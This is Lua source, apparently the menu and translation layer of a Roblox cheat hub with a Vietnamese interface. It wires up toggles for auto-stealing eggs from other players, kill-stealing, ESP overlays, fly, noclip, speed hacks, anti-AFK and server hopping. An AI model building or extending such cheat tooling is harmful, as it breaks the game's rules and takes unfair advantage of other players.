	tbl25.Dropdown(arg, "FuseMaxRarity", "Ghép tới độ hiếm", v, false, nil, "gem", "Orange")
	tbl25.Section(arg, "Bán")
	tbl15.Ui.Preview = tbl25.Paragraph(arg, "Xem trước", "Sẽ bán 0 thú, 0 trứng", "shopping-cart", "Gray")
	tbl25.Button(arg, "Bán ngay", tbl15.Now, "Bán", "Bán theo luật bên dưới", "shopping-cart", "Red")
	tbl25.Toggle(
		arg,
		"AutoSellPets",
		"Tự bán thú",
		"Bán thú yếu, giữ thú được bảo vệ",
		"coins",
		"Yellow"
	)
	tbl25.Dropdown(arg, "SellMaxRarity", "Bán thú tới", v, false, nil, "gem", "Yellow")
	tbl25.Toggle(arg, "AutoSellEggs", "Tự bán trứng", "Bán trứng không cần đặt", "coins", "Yellow")
	tbl25.Dropdown(arg, "EggSellMaxRarity", "Bán trứng tới", v, false, nil, "gem", "Yellow")
	tbl25.Toggle(
		arg,
		"SellWhenFull",
		"Bán khi túi đầy",
		"Hết kẹt vì đầy túi trứng",
		"package",
		"Yellow"
	)
	tbl25.Button(
		arg,
		"Bán sạch thú",
		tbl15.Everything,
		"Bán sạch",
		"Bấm hai lần để xác nhận",
		"trash-2",
		"Red"
	)
	tbl25.Divider(arg, "Tự bán của game")
	tbl25.Toggle(
		arg,
		"GameAutoSell",
		"Dùng tự bán của game",
		"Server tự bán, không cần hub chạy",
		"zap",
		"Teal"
	)
	tbl25.Dropdown(
		arg,
		"GameAutoSellRarities",
		"Game bán các bậc",
		tbl15.Rarities(),
		true,
		"Chưa chọn bậc nào",
		"gem",
		"Teal"
	)
	tbl25.After.GameAutoSell = tbl15.PushGameSell
	tbl25.After.GameAutoSellRarities = tbl15.PushGameSell
	tbl25.Divider(arg, "Không bao giờ bán")
	tbl25.Slider(arg, "KeepBest", "Giữ N thú tốt", 0, 60, 1, "Theo tiền/giây", "shield", "Green")
	local dropdown2 = tbl25.Dropdown
	local speciesNames2 = tbl4.SpeciesNames
	local v3, tbl42

	if speciesNames2 then
		v3 = dropdown2
		tbl42 = speciesNames2
	else
		v3 = dropdown2
		tbl42 = {}
	end

	v3(arg, "KeepSpecies", "Giữ các loài", tbl42, true, "Không bán, không ghép", "paw-print", "Green")
	tbl25.Toggle(arg, "KeepMutated", "Giữ đồ đột biến", nil, "sparkle", "Green")
	tbl25.Toggle(arg, "KeepAura", "Giữ trứng hào quang", nil, "sparkles", "Green")
	tbl25.Toggle(arg, "KeepHalloween", "Giữ đồ Halloween", nil, "moon-star", "Green")
	tbl25.Input(
		arg,
		"SellMinValue",
		"Giữ từ tiền/s",
		"VD 1M",
		"Không bán thứ kiếm từ mức này",
		"wallet",
		"Green"
	)
	tbl25.Section(arg, "Nâng cấp")
	tbl25.Input(arg, "KeepMoney", "Giữ lại tiền", "VD 10M", "Không tiêu dưới mức này", "wallet", "Green")
	tbl25.Toggle(arg, "AutoCollect", "Nhận tiền offline", nil, "coins", "Yellow")
	tbl25.Toggle(arg, "AutoBase", "Tự nâng nhà", "Thêm chỗ đặt trứng", "house", "Teal")
	tbl25.Toggle(
		arg,
		"AutoTreadmillTier",
		"Tự nâng máy chạy",
		"Nâng tới cấp đã chọn",
		"trending-up",
		"Blue"
	)
	tbl25.Slider(arg, "TreadmillTarget", "Máy chạy tới cấp", 1, 12, 1, nil, "gauge", "Blue")
	tbl25.Toggle(arg, "AutoTrail", "Mua vệt tốt nhất", nil, "wind", "Indigo")
	tbl25.Divider(arg, "Phần thưởng")
	tbl25.Toggle(arg, "AutoIndex", "Thưởng sổ thú", nil, "book-open", "Brown")
	tbl25.Toggle(arg, "AutoLimited", "Thưởng trứng giới hạn", nil, "gift", "Pink")
	tbl25.Toggle(arg, "AutoGroup", "Quà nhóm", "Cần đã vào nhóm game", "users", "Gray")
	tbl25.Toggle(arg, "AutoBossMastery", "Mốc Boss Mastery", nil, "trophy", "Orange")
	tbl25.Toggle(arg, "AutoBossShop", "Tự mua shop boss", "Mua lại khi hết hiệu lực", "shopping-cart", "Red")
	tbl25.Dropdown(
		arg,
		"BossShopItems",
		"Món cần mua",
		{ "CashBooster", "SpeedBoost", "TreadmillBooster", "MutationConsumable" },
		true,
		"Tiền x2 · Tốc độ x1.25 · Máy chạy x2 · Thuốc",
		"shopping-cart",
		"Red"
	)
	tbl16.Ui.Stats = tbl25.Paragraph(arg, "Thống kê", "Đang tải", "chart-bar", "Blue")
	tbl16.Ui.Notes = tbl25.Paragraph(arg, "Trạng thái", "Đang chờ", "info", "Gray")
end

tbl25.EventPage = function(arg)
	local panels = {}
	local paragraph = tbl25.Paragraph
	local str

	if tbl17.Summary then
		str = tbl17.Summary() or "-"
	else
		str = "-"
	end

	panels.Live = paragraph(arg, "Đang diễn ra", str, "calendar", "Purple")
	tbl25.Toggle(arg, "AutoEvents", "Tự làm sự kiện", "Tham gia sự kiện đang mở", "sparkles", "Purple")
	tbl25.Section(arg, "Break The Chains")
	panels.BreakTheChains = tbl25.Paragraph(arg, "Jonas Brothers", "Chờ server bật sự kiện", "music", "Purple")
	tbl25.Toggle(
		arg,
		"AutoBreakTheChains",
		"Tự chơi concert",
		"Hoàn thành guitar và phần cheer",
		"guitar",
		"Purple"
	)
	tbl25.Section(arg, "UFO Sightings")
	panels.UFO = tbl25.Paragraph(arg, "UFO", "Chờ UFO xuất hiện", "radar", "Green")
	tbl25.Toggle(
		arg,
		"AutoUFO",
		"Tự làm UFO",
		"Sửa máy, dò tín hiệu, giao trứng, nhặt thưởng và Space Rock",
		"radar",
		"Green"
	)
	tbl25.Toggle(
		arg,
		"AutoUFOTrade",
		"Tự đổi Space Rock",
		"Đổi đủ 500 đá lấy cơ hội Alien Mutation",
		"gem",
		"Purple"
	)
	tbl25.Section(arg, "Đua")
	panels.Race = tbl25.Paragraph(arg, "Race Rally", "Chờ Race Rally mở cổng", "flag", "Yellow")
	tbl25.Toggle(arg, "AutoRace", "Tự đua", "Tự vào và chạy hết đường", "trophy", "Yellow")
	tbl25.Slider(arg, "RaceSpeed", "Tốc độ đua", 135, 400, 5, "Cao quá dễ lỗi vòng", "gauge", "Yellow")
	tbl25.Toggle(arg, "RaceItems", "Tự dùng vật phẩm", nil, "zap", "Yellow")
	tbl25.Toggle(arg, "RaceDodge", "Né bẫy", nil, "shield", "Yellow")
	tbl25.Toggle(arg, "RaceClaim", "Nhận mốc thắng", nil, "gift", "Yellow")
	tbl25.Toggle(arg, "AutoHollow", "Đua The Hollow", "Tự vào khi mở cổng", "trophy", "Purple")
	tbl25.Section(arg, "Đèn xanh đèn đỏ")
	tbl25.Toggle(arg, "RedLightStop", "Đứng yên đèn đỏ", "Không bị bắt lúc đèn đỏ", "shield", "Red")
	tbl25.Toggle(arg, "AutoRedLightEgg", "Lấy trứng đèn đỏ", nil, "target", "Red")
	tbl25.Section(arg, "Sao băng")
	tbl25.Toggle(arg, "AutoShootingStar", "Tự bắt sao băng", nil, "sparkle", "Yellow")
	tbl25.Section(arg, "Trứng admin")
	tbl25.Toggle(arg, "AutoCaptureEgg", "Tự giành trứng", "Giành và giữ trứng admin", "crown", "Orange")
	tbl25.Slider(arg, "CaptureChaseSpeed", "Tốc độ lao tới", 50, 400, 10, nil, "gauge", "Orange")
	tbl25.Dropdown(
		arg,
		"CapturePatrolB",
		"Khu chạy vòng",
		tbl17.Capture.Zones,
		false,
		"Nơi xa nhất khi giữ trứng",
		"map-pin",
		"Orange"
	)
	tbl25.Toggle(
		arg,
		"EventInstant",
		"Chế độ nhanh",
		"Giành và giữ trứng sự kiện tốt hơn nhiều",
		"zap",
		"Orange"
	)
	tbl25.Toggle(
		arg,
		"CaptureMug",
		"Cướp lại từ người khác",
		"Đòi lại trứng khi bị mất",
		"swords",
		"Orange"
	)
	tbl25.Slider(arg, "CaptureHoldHeight", "Độ cao giữ trứng", 0, 300, 5, nil, "arrow-up", "Orange")
	tbl25.Toggle(arg, "AutoTrexRun", "Trứng T-Rex", "Giành trứng T-Rex về nhà", "target", "Orange")
	tbl25.Toggle(
		arg,
		"AutoMonsterEvent",
		"Sự kiện quái vật",
		"Tự nhận cúp sự kiện quái vật",
		"trophy",
		"Purple"
	)
	tbl25.Section(arg, "Dr Scramble")
	tbl25.Toggle(arg, "AutoMech", "Tự đánh boss", nil, "swords", "Red")
	tbl25.Toggle(arg, "MechShield", "Không dính chiêu", nil, "shield", "Red")
	tbl25.Section(arg, "Phòng lab")
	panels.Lab =
		tbl25.Paragraph(arg, "Lab", "Bật một tùy chọn lab để xem công thức", "flask-conical", "Teal")
	tbl25.Toggle(arg, "AutoLab", "Tự đổi lab", "Đổi 3 trứng lấy trứng lab", "flask-conical", "Teal")
	tbl25.Toggle(arg, "LabReroll", "Tự đổi công thức", "Dùng lượt đổi miễn phí", "refresh-cw", "Teal")
	tbl25.Toggle(arg, "StealLabEggs", "Lấy trứng cho lab", "Ưu tiên trứng còn thiếu", "target", "Teal")
	tbl25.Section(arg, "Bướm")
	panels.Butterfly = tbl25.Paragraph(arg, "Bướm", "-", "bug", "Blue")
	tbl25.Toggle(arg, "AutoButterfly", "Tự bắt bướm", nil, "bug", "Blue")
	tbl25.Dropdown(
		arg,
		"ButterflyTiers",
		"Loại bướm",
		tbl17.Butterfly.Tiers,
		true,
		"Chỉ bắt loại đã chọn",
		"list",
		"Blue"
	)
	tbl25.Toggle(arg, "ButterflyTradeUp", "Tự nâng cấp bướm", nil, "shuffle", "Blue")
	tbl25.Toggle(arg, "ButterflyEssence", "Tự chế tinh chất", nil, "gem", "Blue")
	tbl25.Section(arg, "Great Bloom")
	panels.Sakura = tbl25.Paragraph(arg, "Hoa anh đào", "-", "flower", "Pink")
	tbl25.Toggle(arg, "AutoGreatBloom", "Tự đánh cây hoa", "Nhặt pha lê khi Bloom", "flower", "Pink")
	tbl25.Toggle(arg, "AutoIncubator", "Tự dùng lò ấp", "Đột biến trứng bằng pha lê", "flame", "Pink")
	tbl25.Toggle(arg, "IncubatorFullCharge", "Nạp đầy lò", "Tăng tỉ lệ đặc biệt", "zap", "Pink")
	tbl25.Section(arg, "Wisp & Cây phép")
	panels.Wisp = tbl25.Paragraph(arg, "Wisp", "-", "trees", "Green")
	tbl25.Toggle(arg, "AutoWisp", "Nhiệm vụ Wisp", "Mở Cây phép", "trees", "Green")
	tbl25.Section(arg, "Island Wars")
	tbl25.Toggle(arg, "AutoWarsShoot", "Tự bắn", nil, "crosshair", "Orange")
	tbl25.Toggle(arg, "WarsEquip", "Tự cầm súng", nil, "package", "Orange")
	tbl25.Section(arg, "Chưa kiểm chứng")
	tbl25.Toggle(arg, "AutoLightDark", "Ánh sáng vs Bóng tối", "Chưa test", "moon", "Indigo")
	tbl25.Toggle(arg, "AutoSammy", "Sammy", "Chưa test", "zap", "Indigo")
	tbl25.Toggle(arg, "AutoBeanstalk", "Cây đậu thần", "Chưa test", "gift", "Indigo")
	tbl17.Panels = panels
end

tbl25.HalloweenPage = function(arg)
	tbl19.Paragraph = tbl25.Paragraph(arg, "Halloween", tbl19.Text, "moon-star", "Orange")
	tbl25.Toggle(
		arg,
		"AutoHalloweenStack",
		"Farm hết Halloween",
		"Làm mọi hoạt động theo ưu tiên",
		"flame",
		"Orange"
	)

	tbl25.Button(arg, "Vào chiều không gian", function()
		tbl19.Manual(true)
	end, "Vào", nil, "navigation", "Purple")

	tbl25.Button(arg, "Rời chiều không gian", function()
		tbl19.Manual(false)
	end, "Rời", nil, "power", "Gray")

	tbl25.Toggle(arg, "HideTransitions", "Ẩn màn chuyển cảnh", nil, "eye", "Gray")
	tbl25.Section(arg, "Trứng")
	tbl25.Toggle(arg, "AutoHalloweenEggs", "Tự lấy trứng", "Mang trứng về vùng an toàn", "gift", "Orange")
	tbl25.Slider(arg, "HalloweenMaxZone", "Vùng xa nhất", 1, 3, 1, nil, "map-pin", "Orange")
	tbl25.Toggle(arg, "HalloweenRoyal", "Ưu tiên Royal Mimic", "Lấy trước, kể cả vùng 3", "crown", "Yellow")
	tbl25.Toggle(arg, "HalloweenDropHop", "Mang trứng về nhanh", "Ít bị mất trứng hơn", "zap", "Yellow")
	tbl25.Slider(
		arg,
		"HalloweenHopStep",
		"Độ nhanh",
		40,
		200,
		10,
		"Cao = nhanh, dễ mất trứng",
		"gauge",
		"Yellow"
	)
	tbl25.Slider(arg, "HalloweenDrops", "Độ an toàn", 1, 5, 1, "Thấp = an toàn hơn", "shield", "Yellow")
	tbl25.Slider(
		arg,
		"HalloweenRunSpeed",
		"Tốc độ chạy",
		1,
		1.5,
		0.05,
		"Dùng khi không về nhanh",
		"footprints",
		"Yellow"
	)
	tbl25.Toggle(
		arg,
		"HalloweenEggCamp",
		"Chờ sẵn đợt trứng",
		"Lấy trước khi trứng mọc",
		"hourglass",
		"Orange"
	)
	tbl25.Toggle(arg, "AutoHalloweenBuyEgg", "Tự mua trứng", "Dùng kẹo ngô", "shopping-cart", "Green")
	tbl25.Slider(
		arg,
		"HalloweenBuyLimit",
		"Giới hạn mua trứng",
		0,
		200,
		5,
		"Mua đủ số này thì dừng · 0 = không giới hạn",
		"shopping-cart",
		"Green"
	)
	tbl25.Section(arg, "Quái & câu cá")
	tbl25.Toggle(arg, "AutoHalloweenMonsters", "Tự đánh quái", "Lấy kẹo ngô (cần gậy)", "swords", "Red")
	tbl25.Toggle(arg, "HalloweenKS", "Cướp mạng", "Ưu tiên quái sắp chết", "target", "Red")
	tbl25.Toggle(arg, "AutoFish", "Tự câu cá", nil, "anchor", "Teal")
	tbl25.Dropdown(
		arg,
		"FishSpot",
		"Chỗ câu",
		{ "Tự chọn", "Ao chiều Halloween", "Hang cống", "Ao ngoài map" },
		false,
		nil,
		"map-pin",
		"Teal"
	)
	tbl25.Section(arg, "Bí Ngô & Ghouler")
	tbl25.Toggle(arg, "AutoPumpkinMoon", "Trăng Bí Ngô", "Bắt và nộp bí ngô", "moon", "Orange")
	tbl25.Toggle(arg, "AutoPumpkinBoss", "Bí Ngô Vương", "Đánh boss và nhặt quà", "flame", "Red")
	tbl25.Toggle(arg, "PumpkinShield", "Chống đòn boss", nil, "shield-alert", "Red")
	tbl25.Toggle(arg, "AutoPumpkinMastery", "Nhận thưởng thông thạo", nil, "trophy", "Yellow")
	tbl25.Toggle(arg, "AutoGhostBoss", "Ghouler", "Tự hút Ghouler khi xuất hiện", "wind", "Purple")
	tbl25.Section(arg, "Nhiệm vụ")
	tbl25.Toggle(arg, "AutoGhostDog", "Nhiệm vụ Chó Ma", "Lấy vé tàu", "paw-print", "Indigo")
	tbl25.Toggle(arg, "AutoManorKey", "Chìa khóa dinh thự", "Mở cổng dinh thự", "scroll", "Brown")
	tbl25.Section(arg, "Tàu Ma")
	tbl25.Toggle(arg, "AutoTrain", "Tự đi Tàu Ma", "Lên tàu, bắt ma rồi về", "sailboat", "Purple")
	tbl25.Toggle(arg, "TrainTradeSouls", "Đổi linh hồn", nil, "gem", "Purple")
	tbl25.Toggle(arg, "TrainReturn", "Tự về nhà", "Về thế giới chính khi xong", "compass", "Purple")
end

tbl25.VisualPage = function(arg)
	tbl25.Section(arg, "ESP")
	tbl25.Toggle(arg, "EggEsp", "Trứng", "Theo bộ lọc, mục tiêu tô vàng", "eye", "Yellow")
	tbl25.Slider(arg, "EspEggLimit", "Số trứng hiển thị", 10, 200, 5, nil, "list", "Yellow")
	tbl25.Toggle(arg, "PlayerEsp", "Người chơi", "Tên, khoảng cách, trứng đang cầm", "users", "Blue")
	tbl25.Toggle(arg, "GuardEsp", "Bảo vệ", "Đỏ = đuổi kịp bạn", "shield", "Orange")
	tbl25.Toggle(arg, "TrapEsp", "Bẫy", nil, "zap", "Pink")
	tbl25.Toggle(arg, "PlotEsp", "Nhà", "Chủ nhà và thu nhập", "map-pin", "Teal")
	tbl25.Toggle(arg, "HalloweenEsp", "Trứng Halloween", "Màu theo vùng", "trees", "Purple")
	tbl25.Section(arg, "Hiệu năng")
	tbl25.Toggle(arg, "ShowStats", "Hiện FPS / ping", "Góc phải màn hình", "activity", "Teal")
	tbl25.Toggle(arg, "FpsCapOn", "Giới hạn FPS", nil, "gauge", "Yellow")
	tbl25.Slider(arg, "FpsCap", "FPS tối đa", 15, 240, 5, nil, "gauge", "Yellow")
	tbl25.Toggle(arg, "Optimizer", "Giảm lag", "Hạ đồ hoạ, tắt hiệu ứng", "gauge", "Green")
	tbl25.Toggle(arg, "HidePets", "Ẩn thú và trứng", "Trên nhà", "eye", "Gray")
	tbl25.Toggle(arg, "HideOthers", "Ẩn người chơi khác", nil, "users", "Gray")
	tbl25.Toggle(arg, "NoRender", "Tắt hiển thị 3D", "Màn hình đen, nhẹ máy", "eye", "Gray")
end

tbl25.PlayerPage = function(arg)
	tbl25.Section(arg, "Di chuyển")
	tbl25.Toggle(arg, "Fly", "Bay", "Chỉ ở khu trứng · Space lên, Ctrl xuống", "activity", "Blue")
	tbl25.Slider(arg, "FlySpeed", "Tốc độ bay", 30, 300, 5, nil, "gauge", "Blue")
	tbl25.Toggle(arg, "Noclip", "Xuyên tường", nil, "footprints", "Gray")
	tbl25.Toggle(
		arg,
		"WalkSpeedOn",
		"Tốc độ chạy",
		"Tự về tốc độ gốc khi hub di chuyển",
		"gauge",
		"Green"
	)
	tbl25.Slider(arg, "WalkSpeed", "Tốc độ", 16, 1000, 1, nil, "gauge", "Green")
	tbl25.Toggle(arg, "JumpPowerOn", "Lực nhảy", nil, "footprints", "Teal")
	tbl25.Slider(arg, "JumpPower", "Độ cao nhảy", 50, 500, 5, nil, "gauge", "Teal")
	tbl25.Toggle(arg, "InfiniteJump", "Nhảy vô hạn", nil, "footprints", "Indigo")
	tbl25.Section(arg, "Bảo vệ")
	tbl25.Toggle(arg, "AntiRagdoll", "Chống ngã", "Đứng dậy ngay khi bị hất", "shield", "Green")
	tbl25.Toggle(arg, "AntiHitBat", "Né gậy", "Tránh xa người cầm gậy", "shield", "Blue")
	tbl25.Toggle(arg, "AutoHitBat", "Tự đánh gậy", "Bỏ qua khi cầm trứng", "swords", "Red")
	tbl25.Toggle(
		arg,
		"AntiAfk",
		"Chống AFK",
		"Không bị kick hay đẩy sang server khác khi treo máy",
		"activity",
		"Gray"
	)
	tbl25.Section(arg, "Dịch chuyển")

	for _, v in ipairs({
		{ "Home", "Về nhà", "Green" },
		{ "Treadmill", "Tới máy chạy", "Orange" },
		{ "Line", "Tới vạch kẻ", "Blue" },
	}) do
		tbl25.Button(arg, v[2], function()
			tbl21.Go(v[1])
		end, "Đi", nil, "map-pin", v[3])
	end
end

tbl25.SettingsPage = function(arg, arg2)
	tbl25.Section(arg, "Máy chủ")
	tbl22.Info = tbl25.Paragraph(arg, "Server hiện tại", tbl22.InfoText(), "activity", "Blue")

	for _, v in ipairs({
		{ "Random", "Đổi server", "shuffle", "Blue" },
		{ "Small", "Server ít người", "users", "Teal" },
		{ "Ping", "Server ping thấp", "gauge", "Green" },
	}) do
		tbl25.Button(arg, v[2], function()
			tbl22.Hop(v[1])
		end, "Đổi", nil, v[3], v[4])
	end

	tbl25.Button(arg, "Vào lại server", tbl22.Rejoin, "Vào", nil, "refresh-cw", "Orange")
	tbl25.Button(arg, "Sao chép JobId", tbl22.Copy, "Chép", nil, "copy", "Gray")
	tbl25.Input(arg, "JoinJobId", "JobId", "dán JobId", nil, "copy", "Gray")
	tbl25.Button(arg, "Vào theo JobId", tbl22.Join, "Vào", nil, "shuffle", "Indigo")
	tbl25.Toggle(arg, "AutoRejoin", "Tự vào lại", "Khi bị kick", "refresh-cw", "Orange")
	tbl25.Toggle(arg, "AutoReload", "Tự chạy lại hub", "Sau khi đổi server", "refresh-cw", "Green")
	tbl25.Section(arg, "Webhook")
	local v = tbl14.RarityList()
	tbl25.Input(arg, "WebhookUrl", "Link webhook", "https://discord.com/api/webhooks/...", nil, "activity", "Indigo")
	tbl25.Toggle(arg, "WebhookOn", "Bật webhook", nil, "activity", "Indigo")
	tbl25.Toggle(
		arg,
		"WebhookErrors",
		"Báo lỗi script",
		"Gửi stack/line và phase khi lỗi hoặc bị treo",
		"bug",
		"Red"
	)
	tbl25.Toggle(arg, "WebhookPing", "Ping @everyone", nil, "activity", "Red")
	tbl25.Dropdown(arg, "WebhookRarity", "Báo giao từ", v, false, "Độ hiếm trứng đã giao", "gem", "Indigo")
	tbl25.Toggle(arg, "WebhookSpawns", "Báo trứng hiếm", "Khi trứng hiếm xuất hiện", "eye", "Yellow")
	tbl25.Dropdown(arg, "WebhookSpawnRarity", "Độ hiếm tối thiểu", v, false, nil, "gem", "Yellow")
	tbl25.Toggle(
		arg,
		"WebhookSummary",
		"Tổng kết định kỳ",
		"Tiền, thu nhập, đã giao, thời gian",
		"activity",
		"Teal"
	)
	tbl25.Slider(arg, "WebhookMinutes", "Mỗi (phút)", 5, 120, 5, nil, "hourglass", "Teal")
	tbl25.Button(arg, "Gửi thử", tbl23.Test, "Gửi", nil, "activity", "Green")
	tbl25.Section(arg, "Giao diện")
	tbl25.Dropdown(
		arg,
		"Language",
		"Ngôn ngữ",
		tbl25.Locale.Options,
		false,
		"Đổi tên chức năng ngay, tự lưu lựa chọn",
		"globe",
		"Blue"
	)

	tbl25.After.Language = function(arg3)
		tbl25.Locale.Apply(arg3)
		tbl24.Save()
	end

	tbl25.Dropdown(arg, "Theme", "Chủ đề", tbl25.Library.Themes, false, nil, "sparkles", "Pink")
	tbl25.Dropdown(
		arg,
		"TabPosition",
		"Vị trí tab",
		{ "Left", "Top", "Right", "Bottom", "Dock" },
		false,
		nil,
		"layout-dashboard",
		"Blue"
	)
	tbl25.Input(arg, "ToggleKey", "Phím ẩn/hiện", "RightShift", nil, "settings", "Gray")

	tbl25.After.Theme = function(arg3)
		arg2:SetTheme(arg3)
	end

	tbl25.After.TabPosition = function(arg3)
		arg2:SetTabPosition(arg3)
	end

	tbl25.After.ToggleKey = function(arg3)
		arg2:SetToggleKey(arg3)
	end

	tbl25.Section(arg, "Cấu hình")
	tbl25.Toggle(arg, "Console", "Nhật ký console", nil, "scroll", "Gray")

	tbl25.Button(arg, "Lưu cấu hình", function()
		tbl24.Last = nil
		tbl24.Save()
		tbl2.Notify("Cấu hình", "Đã lưu", "check", "Green")
	end, "Lưu", nil, "folder-open", "Teal")

	tbl25.Button(arg, "Về mặc định", function()
		tbl24.Reset()
		tbl2.Notify("Cấu hình", "Đã đặt lại", "refresh-cw", "Orange")
	end, "Đặt lại", nil, "rotate-ccw", "Orange")

	tbl25.Section(arg, "Tắt hub")
	tbl25.Button(arg, "Tắt hub", tbl2.Unload, "Tắt", nil, "power", "Red")
end

tbl25.Pages = {
	{ "Trang chủ", "layout-dashboard", "Blue", tbl25.HomePage },
	{ "Cướp trứng", "download", "Orange", tbl25.StealPage },
	{ "Nhà & Thú", "paw-print", "Green", tbl25.FarmPage },
	{ "Sự kiện", "sparkles", "Pink", tbl25.EventPage },
	{ "Halloween", "moon-star", "Orange", tbl25.HalloweenPage },
	{ "Hiển thị", "radar", "Indigo", tbl25.VisualPage },
	{ "Nhân vật", "user", "Blue", tbl25.PlayerPage },
	{ "Cài đặt", "settings", "Gray", tbl25.SettingsPage },
}

tbl25.Build = function(arg)
	tbl11.Hooks()

	for _, page in ipairs(tbl25.Pages) do
		local ok, result = pcall(page[4], arg:Tab({ Title = page[1], Icon = page[2], Tint = page[3] }), arg)

		if not ok then
			tbl2.Log("ERROR", "Menu " .. page[1] .. ": " .. tostring(result))
		end
	end

	tbl2.Loop(1.5, tbl19.Push)
	tbl21.Start()
end

tbl.Language = "Auto"
tbl25.Locale = { Languages = { "Tiếng Việt", "English", "Bahasa Indonesia" }, Nodes = {} }
tbl25.Locale.Options = { "Auto", "Tiếng Việt", "English", "Bahasa Indonesia" }
tbl25.Locale.Automatic = "English"

tbl25.Locale.Words = {
	["Ngôn ngữ"] = { "Language", "Bahasa" },
	["Đổi tên chức năng ngay, tự lưu lựa chọn"] = {
		"Translate feature names instantly; choice is saved",
		"Terjemahkan nama fitur langsung; pilihan disimpan",
	},
	["Trang chủ"] = { "Home", "Beranda" },
	["Nhà & Thú"] = { "Plot & Pets", "Lahan & Pet" },
	["Hiển thị"] = { "Display", "Tampilan" },
	["Nhân vật"] = { "Character", "Karakter" },
	["Cài đặt"] = { "Settings", "Pengaturan" },
	["Đang làm"] = { "Current activity", "Aktivitas saat ini" },
	["Đang tải..."] = { "Loading...", "Memuat..." },
	["Hiệu quả"] = { "Performance", "Hasil" },
	["Chế độ"] = { "Modes", "Mode" },
	["Cướp trứng"] = { "Steal eggs", "Curi telur" },
	["Farm tiền"] = { "Farm money", "Farm uang" },
	["Sự kiện"] = { "Events", "Event" },
	["Dừng tất cả"] = { "Stop all", "Hentikan semua" },
	["Dừng"] = { "Stop", "Hentikan" },
	["Sự kiện đang mở"] = { "Active events", "Event aktif" },
	["Tự động cướp trứng"] = { "Auto steal eggs", "Otomatis curi telur" },
	["Ưu tiên"] = { "Priority", "Prioritas" },
	["Tiền/s tối thiểu"] = { "Minimum money/s", "Uang/detik minimum" },
	["Lọc"] = { "Filters", "Filter" },
	Khu = { "Zone", "Zona" },
	["Độ hiếm"] = { "Rarity", "Kelangkaan" },
	["Loài"] = { "Species", "Spesies" },
	["Đột biến"] = { "Mutations", "Mutasi" },
	["Ưu tiên loài mới"] = { "Prioritize new species", "Utamakan spesies baru" },
	["Mang về"] = { "Delivery", "Pengantaran" },
	["Về nhanh"] = { "Fast return", "Kembali cepat" },
	["Lấy trứng nhanh V2"] = { "Fast steal V2", "Curi cepat V2" },
	["Tốc độ khi mang"] = { "Carry speed", "Kecepatan membawa" },
	["Nhặt lại khi rơi"] = { "Recover dropped egg", "Ambil kembali telur jatuh" },
	["Nhặt trứng rơi gần"] = { "Collect nearby dropped eggs", "Ambil telur jatuh terdekat" },
	["An toàn"] = { "Safety", "Keamanan" },
	["Né khu lính nhanh"] = { "Avoid fast guards", "Hindari penjaga cepat" },
	["Né trứng bị tranh"] = { "Avoid contested eggs", "Hindari telur diperebutkan" },
	["Chống bẫy"] = { "Anti trap", "Anti jebakan" },
	["Dừng khi túi đầy"] = { "Stop when bag is full", "Berhenti saat tas penuh" },
	["Thêm"] = { "More", "Lainnya" },
	["Chờ ở tổ trứng"] = { "Wait at egg nest", "Tunggu di sarang telur" },
	["Săn người mang trứng"] = { "Hunt egg carriers", "Buru pembawa telur" },
	["Máy chạy"] = { "Treadmill", "Treadmill" },
	["Chạy máy khi rảnh"] = { "Use treadmill while idle", "Gunakan treadmill saat diam" },
	["Luôn ở máy chạy"] = { "Stay on treadmill", "Tetap di treadmill" },
	["Lên máy chạy"] = { "Get on treadmill", "Naik treadmill" },
	["Lên"] = { "Get on", "Naik" },
	["Xuống máy chạy"] = { "Leave treadmill", "Turun dari treadmill" },
	["Xuống"] = { "Get off", "Turun" },
	["Trực tiếp"] = { "Live", "Langsung" },
	["Trứng tốt nhất"] = { "Best egg", "Telur terbaik" },
	["Thống kê"] = { "Statistics", "Statistik" },
	["Lỗi gần đây"] = { "Recent errors", "Kesalahan terbaru" },
	["Chưa có lỗi"] = { "No errors", "Tidak ada kesalahan" },
	["Bỏ chặn trứng"] = { "Clear blocked eggs", "Hapus blokir telur" },
	["Xoá"] = { "Clear", "Hapus" },
	["Copy lỗi gần nhất"] = { "Copy latest error", "Salin kesalahan terakhir" },
	["Đặt & ấp"] = { "Place & Hatch", "Tempatkan & Tetaskan" },
	["Nhà"] = { "Plot", "Lahan" },
	["Tự đặt trứng"] = { "Auto place eggs", "Otomatis tempatkan telur" },
	["Ưu tiên đặt"] = { "Placement priority", "Prioritas penempatan" },
	["Độ hiếm được đặt"] = { "Placement rarities", "Kelangkaan untuk ditempatkan" },
	["Đặt sau N lần"] = { "Place after N steals", "Tempatkan setelah N pencurian" },
	["Tự nở trứng"] = { "Auto hatch eggs", "Otomatis tetaskan telur" },
	["Nở từ độ hiếm"] = { "Minimum hatch rarity", "Kelangkaan minimum penetasan" },
	["Tự dùng thuốc"] = { "Auto use potions", "Otomatis gunakan ramuan" },
	["Loại thuốc"] = { "Potion type", "Jenis ramuan" },
	["Thú cưng"] = { "Pets", "Pet" },
	["Mặc thú tốt nhất"] = { "Equip best pets", "Pakai pet terbaik" },
	["Yêu thích"] = { "Favorites", "Favorit" },
	["Tự thích thú"] = { "Auto favorite pets", "Otomatis favoritkan pet" },
	["Thích từ độ hiếm"] = { "Minimum favorite rarity", "Kelangkaan minimum favorit" },
	["Thích thú đột biến"] = { "Favorite mutated pets", "Favoritkan pet mutasi" },
	["Thích các loài"] = { "Favorite species", "Spesies favorit" },
	["Ghép"] = { "Fuse", "Gabungkan" },
	["Ghép thú"] = { "Pet fusion", "Penggabungan pet" },
	["Tự ghép thú"] = { "Auto fuse pets", "Otomatis gabungkan pet" },
	["Ghép tới độ hiếm"] = { "Maximum fusion rarity", "Kelangkaan maksimum gabungan" },
	["Bán"] = { "Sell", "Jual" },
	["Xem trước"] = { "Preview", "Pratinjau" },
	["Bán ngay"] = { "Sell now", "Jual sekarang" },
	["Tự bán thú"] = { "Auto sell pets", "Otomatis jual pet" },
	["Bán thú tới"] = { "Maximum pet sell rarity", "Kelangkaan maksimum pet dijual" },
	["Tự bán trứng"] = { "Auto sell eggs", "Otomatis jual telur" },
	["Bán trứng tới"] = { "Maximum egg sell rarity", "Kelangkaan maksimum telur dijual" },
	["Bán khi túi đầy"] = { "Sell when bag is full", "Jual saat tas penuh" },
	["Bán sạch thú"] = { "Sell all pets", "Jual semua pet" },
	["Bán sạch"] = { "Sell all", "Jual semua" },
	["Tự bán của game"] = { "Game auto sell", "Penjualan otomatis game" },
	["Dùng tự bán của game"] = { "Use game auto sell", "Gunakan penjualan otomatis game" },
	["Game bán các bậc"] = { "Game sell rarities", "Kelangkaan dijual oleh game" },
